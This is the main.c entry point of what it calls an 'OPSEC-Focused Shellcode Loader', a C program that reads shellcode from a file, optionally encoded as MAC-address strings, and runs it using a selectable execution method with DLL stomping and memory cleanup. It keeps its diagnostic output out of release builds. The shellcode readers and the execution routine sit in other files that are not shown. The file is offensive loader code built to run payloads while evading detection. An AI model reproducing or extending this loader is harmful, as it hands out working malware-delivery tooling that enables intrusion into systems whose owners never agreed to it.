/*
 * main.c - Entry point
 *
 * OPSEC-Focused Shellcode Loader
 * Full Production PoC
 */

#include "../include/loader.h"
#include "../include/file_ops.h"
#include "../include/execution.h"
#include "../include/utils.h"

int main(int argc, char* argv[]) {
    LOADER_CONFIG config = {0};
    SHELLCODE_CONTEXT shellcodeCtx = {0};
    LOADER_ERROR result;

    // Print banner
    PrintBanner();

    // Parse command line arguments
    result = ParseCommandLine(argc, argv, &config);
    if (result != LOADER_SUCCESS) {
        PrintUsage(argv[0]);
        return result;
    }

#ifdef DEBUG
    if (config.verbose) {
        PrintConfig(&config);
    }
#endif

    // ===============================================================
    // STAGE 1: PAYLOAD LOADING/STAGING
    // ===============================================================
#ifdef DEBUG
    printf("\n");
    PrintInfo("===============================================================");
    PrintInfo(" STAGE 1: PAYLOAD LOADING/STAGING");
    PrintInfo("===============================================================");
    printf("\n");
#endif

    if (config.use_mac) {
        // Load from MAC addresses file
        result = ReadShellcodeFromMACFile(config.filename, &shellcodeCtx);
        if (result != LOADER_SUCCESS) {
#ifdef DEBUG
            printf("[-] Failed to load shellcode from MAC file: %s\n", GetErrorString(result));
#endif
            return result;
        }
    } else {
        // Load from file
        result = ReadShellcodeFromFile(config.filename, &shellcodeCtx);
        if (result != LOADER_SUCCESS) {
#ifdef DEBUG
            printf("[-] Failed to load shellcode: %s\n", GetErrorString(result));
#endif
            return result;
        }
    }

#ifdef DEBUG
    PrintSuccess("Shellcode loaded successfully");
    printf("[+] Size: %zu bytes\n", shellcodeCtx.size);

    if (config.verbose) {
        DisplayShellcodeInfo(shellcodeCtx.buffer, shellcodeCtx.size);
    }
#endif

    // ===============================================================
    // STAGE 2: EXECUTE SHELLCODE
    // ===============================================================
#ifdef DEBUG
    printf("\n");
    PrintInfo("===============================================================");
    PrintInfo(" STAGE 2: EXECUTION");
    PrintInfo("===============================================================");
    printf("\n");

    printf("[*] Execution method: %s\n", GetMethodName(config.method));
#endif

    if (config.pause_before_exec) {
        PrintWarning("Press ENTER to execute shellcode (CTRL+C to abort)...");
        getchar();
    }

    result = ExecuteShellcode(&shellcodeCtx, config.method, config.stomp_dll);
    if (result != LOADER_SUCCESS) {
#ifdef DEBUG
        printf("[-] Execution failed: %s\n", GetErrorString(result));
#endif
        goto cleanup;
    }

    PrintSuccess("Execution completed");

    // ===============================================================
    // STAGE 3: CLEANUP
    // ===============================================================
cleanup:
#ifdef DEBUG
    printf("\n");
    PrintInfo("===============================================================");
    PrintInfo(" STAGE 3: CLEANUP");
    PrintInfo("===============================================================");
    printf("\n");
#endif

    if (config.cleanup_on_exit && shellcodeCtx.buffer) {
        SecureZeroMemory(shellcodeCtx.buffer, shellcodeCtx.size);
        free(shellcodeCtx.buffer);
        PrintSuccess("Shellcode buffer zeroed and freed");
    }

    if (shellcodeCtx.execMemory) {
        CleanupExecutableMemory(shellcodeCtx.execMemory, shellcodeCtx.size);
    }

#ifdef DEBUG
    printf("\n[*] Loader exiting with code: %d\n", result);
#endif
    return result;
}
